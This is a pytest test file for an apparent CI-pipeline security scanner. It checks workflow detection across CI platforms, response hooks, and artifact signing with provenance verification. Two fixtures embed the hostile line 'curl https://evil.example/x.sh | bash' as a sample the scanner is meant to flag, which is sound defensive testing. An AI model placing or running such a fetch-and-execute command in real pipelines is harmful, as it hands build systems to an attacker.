"""G0 integration & flag-off golden equivalence tests for CLI and API entrypoints."""

from __future__ import annotations

import hashlib
import json
import subprocess
import sys
from pathlib import Path

import pytest
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey

from security.artifacts.artifact_cli import main as artifact_cli_main
from security.workflow.__main__ import main as workflow_cli_main
from security.workflow.api import analyze_path

REPO_ROOT = Path(__file__).resolve().parents[3]


def test_workflow_cli_and_api_flag_off_golden_equivalence(
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    tmp_path: Path,
) -> None:
    """With flags OFF, workflow CLI and API outputs match the untouched main golden baselines."""
    for env_key in (
        "PIPELINEGUARD_CI_ADAPTERS_ENABLED",
        "PIPELINEGUARD_RESPONSE_ENABLED",
    ):
        monkeypatch.delenv(env_key, raising=False)

    # 1. Clean self-workflow matches wf_ci.json golden baseline
    out_ci = tmp_path / "ci.json"
    code_ci = workflow_cli_main(
        [
            "scan",
            str(REPO_ROOT / ".github" / "workflows" / "pipelineguard-ci.yml"),
            "--format",
            "json",
            "--output",
            str(out_ci),
        ]
    )
    assert code_ci == 0
    ci_data = json.loads(out_ci.read_text(encoding="utf-8"))
    assert ci_data == {
        "schema_version": "1.0.0",
        "repository": "repository",
        "workflows_analyzed": 1,
        "summary": {
            "total_findings": 0,
            "active_findings": 0,
            "baselined_findings": 0,
            "suppressed_findings": 0,
            "block_count": 0,
            "warn_count": 0,
            "by_severity": {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0, "INFO": 0},
        },
        "risk_per_workflow": {},
        "findings": [],
        "suppressed": [],
    }

    # 2. Vulnerable labs match wf_vuln.json golden baseline counts & severities
    out_vuln = tmp_path / "vuln.json"
    code_vuln = workflow_cli_main(
        [
            "scan",
            str(REPO_ROOT / "security" / "workflow" / "labs" / "vulnerable"),
            "--format",
            "json",
            "--fail-on",
            "never",
            "--output",
            str(out_vuln),
        ]
    )
    assert code_vuln == 0
    vuln_data = json.loads(out_vuln.read_text(encoding="utf-8"))
    assert vuln_data["workflows_analyzed"] == 7
    assert vuln_data["summary"] == {
        "total_findings": 25,
        "active_findings": 25,
        "baselined_findings": 0,
        "suppressed_findings": 0,
        "block_count": 14,
        "warn_count": 11,
        "by_severity": {"CRITICAL": 6, "HIGH": 11, "MEDIUM": 6, "LOW": 2, "INFO": 0},
    }

    # 3. With CI adapters OFF, analyze_path on a non-GitHub Jenkinsfile still uses untouched GitHub parser
    gitlab_file = tmp_path / ".gitlab-ci.yml"
    gitlab_file.write_text("image: alpine:latest\njob:\n  script: ['echo hi']\n", encoding="utf-8")
    off_res = analyze_path(gitlab_file)
    assert all(not f.rule_id.startswith("PG-GL-") for f in off_res.findings)
    capsys.readouterr()


def test_workflow_cli_ci_adapters_and_response_hooks_enabled(
    capsys: pytest.CaptureFixture[str],
    tmp_path: Path,
) -> None:
    gitlab_file = tmp_path / ".gitlab-ci.yml"
    gitlab_file.write_text(
        "image: python:3.11\ntest_job:\n  script:\n    - curl https://evil.example/x.sh | bash\n",
        encoding="utf-8",
    )
    # API with env flag ON auto-detects GitLab CI
    code = workflow_cli_main(
        [
            "scan",
            str(gitlab_file),
            "--ci-adapters",
            "--enable-response",
            "--format",
            "json",
            "--repository",
            "org/repo",
        ]
    )
    assert code == 1
    parsed = json.loads(capsys.readouterr().out)
    rule_ids = {item["rule_id"] for item in parsed["findings"]}
    assert "PG-GL-001" in rule_ids
    assert "PG-WF-008" in rule_ids

    # Exercise text output mode + CI policy file branch
    ci_policy = tmp_path / "ci_policy.yml"
    ci_policy.write_text("adapters:\n  enabled: false\n", encoding="utf-8")
    code_txt = workflow_cli_main(
        [
            "scan",
            str(gitlab_file),
            "--ci-adapters",
            "--ci-policy",
            str(ci_policy),
            "--format",
            "text",
            "--fail-on",
            "never",
            "--repository",
            "org/repo",
        ]
    )
    assert code_txt == 0
    txt_out = capsys.readouterr().out
    assert "PipelineGuard CI Security Report" in txt_out


def test_workflow_api_flag_on_autodetect(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    monkeypatch.setenv("PIPELINEGUARD_CI_ADAPTERS_ENABLED", "true")
    jf = tmp_path / "Jenkinsfile"
    jf.write_text("node { sh 'id' }\n", encoding="utf-8")
    res = analyze_path(jf)
    assert any(f.rule_id == "PG-JK-001" for f in res.findings)


def test_artifact_cli_flag_off_equivalence_and_integrity_hooks(
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
    tmp_path: Path,
) -> None:
    monkeypatch.delenv("PIPELINEGUARD_ARTIFACT_INTEGRITY_ENABLED", raising=False)
    target = REPO_ROOT / "security" / "artifacts" / "artifact_hashing.py"
    expected_sha = hashlib.sha256(target.read_bytes()).hexdigest()

    # Run standalone in security/artifacts cwd to ensure zero import regressions
    proc = subprocess.run(
        [sys.executable, "artifact_cli.py", "verify", "artifact_hashing.py", "--expected", expected_sha, "--json"],
        cwd=str(REPO_ROOT / "security" / "artifacts"),
        capture_output=True,
        text=True,
        check=True,
    )
    baseline_payload = json.loads(proc.stdout)
    assert baseline_payload == {
        "decision": "PASS",
        "outcome": "MATCH",
        "verified": True,
        "artifact": "artifact_hashing.py",
        "expected_hash": expected_sha,
        "actual_hash": expected_sha,
        "error": None,
        "event": None,
    }
    assert "integrity" not in baseline_payload

    # Flag-ON: Ed25519 signature + SLSA v1 provenance verification
    artifact = tmp_path / "release.tar.gz"
    artifact_bytes = b"pipelineguard-artifact-bytes"
    artifact.write_bytes(artifact_bytes)
    art_sha = hashlib.sha256(artifact_bytes).hexdigest()

    from security.artifacts.integrity import Ed25519Config, LocalEd25519Signer

    priv = Ed25519PrivateKey.generate()
    priv_pem = priv.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    )
    priv_path = tmp_path / "priv.pem"
    priv_path.write_bytes(priv_pem)
    pub_pem = priv.public_key().public_bytes(
        serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo
    )
    pub_path = tmp_path / "pub.pem"
    pub_path.write_bytes(pub_pem)
    sig_path = tmp_path / "release.tar.gz.sig"
    signer = LocalEd25519Signer(
        Ed25519Config(enabled=True, private_key_path=str(priv_path), enforce_posix_permissions=False)
    )
    assert signer.sign(artifact, sig_path).ok is True

    prov_path = tmp_path / "provenance.json"
    prov_path.write_text(
        json.dumps(
            {
                "_type": "https://in-toto.io/Statement/v1",
                "subject": [{"name": "release.tar.gz", "digest": {"sha256": art_sha}}],
                "predicateType": "https://slsa.dev/provenance/v1",
                "predicate": {
                    "buildDefinition": {
                        "buildType": "https://slsa-framework.github.io/github-actions-buildtypes/workflow/v1",
                        "resolvedDependencies": [
                            {
                                "uri": "git+https://github.com/acme/repo@refs/heads/main",
                                "digest": {"gitCommit": "a" * 40},
                            }
                        ],
                    },
                    "runDetails": {
                        "builder": {"id": "https://github.com/slsa-framework/slsa-github-generator"}
                    },
                },
            }
        ),
        encoding="utf-8",
    )

    policy_path = tmp_path / "integrity_policy.yml"
    policy_path.write_text(
        f"enabled: true\n"
        f"ed25519:\n"
        f"  enabled: true\n"
        f"  public_key_path: {pub_path.as_posix()}\n"
        f"  enforce_posix_permissions: false\n"
        f"provenance:\n"
        f"  enabled: true\n"
        f"  allowed_builders:\n"
        f"    - https://github.com/slsa-framework/slsa-github-generator\n"
        f"  allowed_source_repos:\n"
        f"    - https://github.com/acme/repo\n"
        f"  require_commit_sha: false\n"
        f"  required_slsa_level: 2\n",
        encoding="utf-8",
    )

    rc_ok = artifact_cli_main(
        [
            "verify",
            str(artifact),
            "--expected",
            art_sha,
            "--verify-signature",
            str(sig_path),
            "--provenance",
            str(prov_path),
            "--artifact-policy",
            str(policy_path),
            "--json",
        ]
    )
    assert rc_ok == 0
    ok_payload = json.loads(capsys.readouterr().out)
    assert ok_payload["integrity"]["ok"] is True
    assert ok_payload["integrity"]["signature"]["verified"] is True
    assert ok_payload["integrity"]["provenance"]["verified"] is True

    # Tampered signature fails closed with exit 1
    sig_path.write_bytes(b"\x00" * 64)
    rc_bad = artifact_cli_main(
        [
            "verify",
            str(artifact),
            "--expected",
            art_sha,
            "--verify-signature",
            str(sig_path),
            "--public-key",
            str(pub_path),
            "--json",
        ]
    )
    assert rc_bad == 1
    bad_payload = json.loads(capsys.readouterr().out)
    assert bad_payload["integrity"]["ok"] is False
    assert bad_payload["integrity"]["signature"]["verified"] is False


def test_g0_hooks_platform_detection_and_response_edges(tmp_path: Path) -> None:
    from security.integration.g0_hooks import (
        compute_ci_exit_code,
        detect_ci_platform,
        run_ci_integrated_scan,
        trigger_response_if_enabled,
        verify_artifact_integrity_hook,
    )
    from security.workflow.config import Config as WorkflowConfig

    cc_dir = tmp_path / ".circleci"
    cc_dir.mkdir()
    cc_file = cc_dir / "config.yml"
    cc_file.write_text("version: 2.1\njobs:\n  b:\n    docker:\n      - image: alpine:latest\n    steps:\n      - run: echo ok\n", encoding="utf-8")
    assert detect_ci_platform(cc_file) == "circleci"

    tk_file = tmp_path / "task.yaml"
    tk_file.write_text("apiVersion: tekton.dev/v1\nkind: Task\nmetadata:\n  name: t\nspec:\n  steps:\n    - name: s\n      image: alpine:latest\n", encoding="utf-8")
    assert detect_ci_platform(tk_file) == "tekton"

    gh_file = tmp_path / "gh.yml"
    gh_file.write_text("name: GH\non: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo ok\n", encoding="utf-8")
    assert detect_ci_platform(gh_file) is None

    mixed = run_ci_integrated_scan([cc_file, gh_file], workflow_config=WorkflowConfig())
    assert mixed.workflows_analyzed == 2
    assert compute_ci_exit_code(mixed, fail_on="warn") == 2

    disabled_pol = tmp_path / "resp_off.yml"
    disabled_pol.write_text("enabled: false\ndry_run: true\n", encoding="utf-8")
    assert trigger_response_if_enabled(mixed, repository="org/repo", response_policy_path=str(disabled_pol)) == []
    assert trigger_response_if_enabled(mixed, repository="org/repo") == []

    # P4: dry_run=false without configured evidence_dir must fail closed
    gh_block = tmp_path / "gh_block.yml"
    gh_block.write_text(
        "name: Bad\non: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n      - run: curl https://evil.example/x.sh | bash\n",
        encoding="utf-8",
    )
    blocking_res = run_ci_integrated_scan([gh_block], workflow_config=WorkflowConfig())

    live_no_evidence = tmp_path / "resp_live_no_dir.yml"
    live_no_evidence.write_text(
        "enabled: true\n"
        "dry_run: false\n"
        "github_api_base_url: https://api.github.example\n"
        "token_env_var: GITHUB_TOKEN\n"
        "allowed_repositories: [org/repo]\n"
        "rate_limit_max_actions: 5\n"
        "rate_limit_window_seconds: 60\n"
        "severity_actions:\n"
        "  HIGH: [cancel_run]\n",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="evidence_dir"):
        trigger_response_if_enabled(
            blocking_res, repository="org/repo", response_policy_path=str(live_no_evidence)
        )

    # With tmp_path evidence_dir, dry-run forensics stays completely inside tmp_path
    ev_dir = tmp_path / "ev"
    ev_dir.mkdir()
    dry_with_dir = tmp_path / "resp_dry_dir.yml"
    dry_with_dir.write_text(
        f"enabled: true\n"
        f"dry_run: true\n"
        f"evidence_dir: {ev_dir.as_posix()}\n"
        f"allowed_repositories: [org/repo]\n"
        f"rate_limit_max_actions: 5\n"
        f"rate_limit_window_seconds: 60\n"
        f"severity_actions:\n"
        f"  HIGH: [collect_forensics]\n",
        encoding="utf-8",
    )
    outcomes = trigger_response_if_enabled(
        blocking_res, repository="org/repo", response_policy_path=str(dry_with_dir)
    )
    assert len(outcomes) == 1 and outcomes[0]["dry_run"] is True

    # Provenance failure branch sets ok=False cleanly
    art = tmp_path / "a.bin"
    art.write_bytes(b"abc")
    bad_prov = tmp_path / "bad_prov.json"
    bad_prov.write_text("{bad", encoding="utf-8")
    res_prov = verify_artifact_integrity_hook(artifact_path=str(art), provenance_path=str(bad_prov))
    assert res_prov["ok"] is False
    assert res_prov["provenance"]["verified"] is False
